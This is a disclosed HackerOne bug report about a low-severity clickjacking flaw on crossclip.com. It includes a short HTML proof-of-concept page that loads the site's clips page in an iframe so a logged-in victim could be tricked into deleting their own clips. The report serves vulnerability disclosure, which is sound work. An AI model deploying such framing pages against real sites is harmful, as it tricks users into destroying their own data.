---
title: "clickjacking on deleting user's clips [https://crossclip.com/clips]"
type: raw-vuln-report
source: hackerone
program: logitech
platform_id: "1294767"
url: https://hackerone.com/reports/1294767
severity: low
state: closed
published: 2021-11-05
submitted: 2021-08-08
fetched_at: 2026-11-04
immutable: true
---

# clickjacking on deleting user's clips [https://crossclip.com/clips]

## Report Details
- **Report ID**: 1294767
- **URL**: https://hackerone.com/reports/1294767
- **State**: Closed
- **Severity**: low
- **Submitted**: 2021-08-08T00:02:21.717Z
- **Disclosed**: 2021-11-05T20:39:29.102Z

## Reporter
- **Username**: ibrahimatix0x01
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: logitech

## Vulnerability Information
## Summary:
An attacker can trick  victim to delete his own clips on https://crossclip.com/clips.
## Steps To Reproduce:
{F1403810}
  1. Login
  1. Create an HTML file with the following code.
```
<html lang="en-US">
<head>
<meta charset="UTF-8">
<title>I-Frame</title>
</head>
<body>
<center><h1>THIS PAGE IS VULNERABLE TO CLICKJACKING</h1>

<iframe src="https://crossclip.com/clips" frameborder="0 px" height="1200px" width="1920px"></iframe>
</center>
</body>
</html>

```
  

## Supporting Material/References:
{F1403810}

## Impact

tricking user to delete his own clips

## Attachments
- POC.webm
